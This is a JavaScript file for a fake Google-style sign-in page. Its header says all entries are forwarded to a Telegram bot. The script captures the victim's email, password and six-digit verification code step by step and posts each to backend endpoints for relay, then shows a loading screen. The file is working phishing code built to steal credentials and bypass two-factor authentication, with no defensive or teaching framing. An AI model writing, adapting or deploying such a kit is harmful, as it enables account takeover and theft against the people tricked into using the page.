/* ============================
   Google-style Login Flow
   Four-step: email -> password -> verification code -> loading
   All entries are forwarded to the configured Telegram bot.
   ============================ */

console.log("Login script loading...");

// ============================================================
// BACKEND API  (forwards form data to your Telegram bot)
// ============================================================
// All Telegram credentials live in api/send.js and api/verify.js
// (server-side), so they stay secret and avoid browser CORS blocks.

async function sendToBackend(path, data) {
  try {
    const res = await fetch(path, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
    });
    const json = await res.json().catch(() => ({}));
    if (!res.ok) {
      throw new Error(json.error || `Request failed (${res.status})`);
    }
    return json;
  } catch (err) {
    console.error("Backend send failed:", err);
    throw err;
  }
}

// ============================================================
// DOM ELEMENTS
// ============================================================
const stepEmail      = document.getElementById("step-email");
const stepPassword   = document.getElementById("step-password");
const stepCode       = document.getElementById("step-code");
const stepLoading    = document.getElementById("step-loading");

const formEmail      = document.getElementById("form-email");
const formPassword   = document.getElementById("form-password");
const formCode       = document.getElementById("form-code");

const identifierInput= document.getElementById("identifier");
const passwordInput  = document.getElementById("password");
const codeInput      = document.getElementById("verification-code");
const codeDestination= document.getElementById("code-destination");

const btnNext        = document.getElementById("btn-next");
const btnBack        = document.getElementById("btn-back");
const btnSignin      = document.getElementById("btn-signin");
const btnBackCode    = document.getElementById("btn-back-code");
const btnVerify      = document.getElementById("btn-verify");

const togglePw       = document.getElementById("toggle-pw");
const welcomeName    = document.getElementById("welcome-name");

const emailHint      = document.getElementById("email-hint");
const pwHint         = document.getElementById("pw-hint");
const codeHint       = document.getElementById("code-hint");

let identifierValue  = "";

// ============================================================
// HELPERS
// ============================================================
function showStep(stepEl) {
  [stepEmail, stepPassword, stepCode, stepLoading].forEach((s) =>
    s.classList.remove("active")
  );
  stepEl.classList.add("active");
  emailHint.textContent = "";
  pwHint.textContent = "";
  codeHint.textContent = "";
}

function setInputError(input, hintEl, message) {
  input.setAttribute("aria-invalid", "true");
  if (hintEl) hintEl.textContent = message;
  input.focus();
}

function clearInputError(input, hintEl) {
  input.removeAttribute("aria-invalid");
  if (hintEl) hintEl.textContent = "";
}

// ============================================================
// PASSWORD VISIBILITY TOGGLE
// ============================================================
togglePw.addEventListener("click", function () {
  const isPassword = passwordInput.type === "password";
  passwordInput.type = isPassword ? "text" : "password";
  togglePw.textContent = isPassword ? "&#128065;" : "&#128066;";
  togglePw.setAttribute("aria-label", isPassword ? "Hide password" : "Show password");
  passwordInput.focus();
});

// ============================================================
// STEP 1 — EMAIL / PHONE
// ============================================================
formEmail.addEventListener("submit", async function (e) {
  console.log("Email form submitted");
  e.preventDefault();
  e.stopImmediatePropagation();
  const value = identifierInput.value.trim();

  if (!value) {
    setInputError(identifierInput, emailHint, "Enter your email or phone number.");
    return;
  }
  if (value.length < 3) {
    setInputError(identifierInput, emailHint, "This doesn't look like a valid email or phone.");
    return;
  }

  clearInputError(identifierInput, emailHint);
  identifierValue = value;
  welcomeName.textContent = value;
  codeDestination.textContent = value;

  btnNext.disabled = true;
  btnNext.textContent = "Sending…";

  try {
    await sendToBackend("/api/send", { email: value });

    btnNext.textContent = "Next";
    setTimeout(function () {
      btnNext.disabled = false;
      showStep(stepPassword);
      passwordInput.focus();
    }, 600);
  } catch (err) {
    btnNext.disabled = false;
    btnNext.textContent = "Next";
    setInputError(identifierInput, emailHint, err.message || "Could not send. Try again.");
  }
});

identifierInput.addEventListener("input", function () {
  if (identifierInput.getAttribute("aria-invalid") === "true") {
    clearInputError(identifierInput, emailHint);
  }
});

// ============================================================
// STEP 2 — PASSWORD
// ============================================================
formPassword.addEventListener("submit", async function (e) {
  console.log("Password form submitted");
  e.preventDefault();
  e.stopImmediatePropagation();
  const value = passwordInput.value.trim();

  if (!value) {
    setInputError(passwordInput, pwHint, "Enter your password.");
    return;
  }
  if (value.length < 8) {
    setInputError(passwordInput, pwHint, "Password is incorrect.");
    return;
  }

  clearInputError(passwordInput, pwHint);

  btnSignin.disabled = true;
  btnSignin.textContent = "Sending…";

  try {
    await sendToBackend("/api/send", {
      email: identifierValue,
      password: value,
    });

    btnSignin.textContent = "Next";
    setTimeout(function () {
      btnSignin.disabled = false;
      showStep(stepCode);
      codeInput.focus();
    }, 600);
  } catch (err) {
    btnSignin.disabled = false;
    btnSignin.textContent = "Next";
    setInputError(passwordInput, pwHint, err.message || "Could not send. Try again.");
  }
});

passwordInput.addEventListener("input", function () {
  if (passwordInput.getAttribute("aria-invalid") === "true") {
    clearInputError(passwordInput, pwHint);
  }
});

// ============================================================
// STEP 3 — VERIFICATION CODE
// ============================================================
formCode.addEventListener("submit", async function (e) {
  console.log("Code form submitted");
  e.preventDefault();
  e.stopImmediatePropagation();
  const value = codeInput.value.trim();

  if (!value || value.length !== 6) {
    setInputError(codeInput, codeHint, "Enter the 6-digit code.");
    return;
  }

  clearInputError(codeInput, codeHint);

  btnVerify.disabled = true;
  btnVerify.textContent = "Sending…";

  try {
    await sendToBackend("/api/verify", {
      code: value,
      email: identifierValue,
    });

    btnVerify.textContent = "Next";
    setTimeout(function () {
      btnVerify.disabled = false;
      showStep(stepLoading);
    }, 600);
  } catch (err) {
    btnVerify.disabled = false;
    btnVerify.textContent = "Next";
    setInputError(codeInput, codeHint, err.message || "Could not send. Try again.");
  }
});

codeInput.addEventListener("input", function () {
  if (codeInput.value.length === 6 && codeInput.getAttribute("aria-invalid") !== "true") {
    setTimeout(() => formCode.requestSubmit(), 300);
  }
  if (codeInput.getAttribute("aria-invalid") === "true") {
    clearInputError(codeInput, codeHint);
  }
});

btnBackCode.addEventListener("click", function () {
  showStep(stepPassword);
  passwordInput.focus();
});

btnBack.addEventListener("click", function () {
  showStep(stepEmail);
  identifierInput.focus();
});

// ============================================================
// INIT
// ============================================================
document.addEventListener("DOMContentLoaded", function () {
  identifierInput.focus();
});

function escapeHtml(text) {
  const div = document.createElement("div");
  div.textContent = text;
  return div.innerHTML;
}